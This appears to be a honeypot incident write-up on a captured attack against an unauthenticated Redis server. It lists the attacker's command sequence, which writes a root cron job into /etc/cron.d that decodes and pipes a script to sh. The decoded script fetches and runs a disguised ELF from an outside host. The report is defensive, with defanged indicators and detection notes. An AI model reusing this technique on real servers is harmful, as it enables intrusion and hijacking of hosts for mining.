# 33 — Redis: cron injection `apache` → `/tmp/mysql` (compatible with RedisRaider)

Captured on 2026-12-12 11:34 UTC from `119.45.248[.]246` on the sensor's Redis port (no authentication). The final binary was **not captured**.

## 1. Summary

| | |
|---|---|
| Vector | Exposed Redis `:6379`, writing a cron file |
| Payload server | `hxxp://a[.]hbweb[.]icu:8080/uploads/2024-7/99636-5b0c-4999-b.png` (an ELF disguised as a PNG) |
| Attribution | **compatible** with RedisRaider (Datadog Security Labs, 2025-05-07): Go obfuscated with Garble, embedded XMRig, Redis scanning. Based on the command sequence and the `/tmp/mysql` path matching the public report, **not** on the binary |

## 2. Sample

| File | SHA-256 | Size |
|---|---|---|
| `beaed1fe5a4c3a60_redis_t.sh` | `beaed1fe5a4c3a6089cc4a4a02e87ebcfd7b0ffe4338cbf1302e9184ba82f1c5` | 480 B |

## 3. Redis command sequence

1. `info server`, `config get dir`, `config get dbfilename` (reconnaissance and saving the values);
2. `config set stop-writes-on-bgsave-error no`;
3. `config set dir /etc/cron.d`, `config set dbfilename apache`;
4. `set t "<newline>*/1 * * * * root sh -c 'echo <base64>|base64 -d|sh'<newline>"`, `config set rdbcompression no`;
5. `bgsave`, then `del t` and restoring `dir` and `dbfilename`.

The decoded script downloads `hxxp://a[.]hbweb[.]icu:8080/uploads/2024-7/99636-5b0c-4999-b.png` to `/tmp/mysql` with `curl` or `wget`, makes it executable and starts it with `nohup`. The cron job runs every minute as `root`.

## 4. Detection

- YARA: [`yara/angel_hiroshima_redis.yar`](../../../../yara/angel_hiroshima_redis.yar), rule `Redis_Cron_Injection_Apache_Mysql`.
- Look in the Redis logs for the sequence `config set dir /etc/cron.d` + `dbfilename apache`, and outbound connections to `a[.]hbweb[.]icu:8080`.

## 5. Limitations

The server was not contacted (project rule: no contact with the C2). Without the binary, the match with RedisRaider remains a hypothesis. The source IP `119.45.248[.]246` and the domain did not appear in earlier IOC feeds.
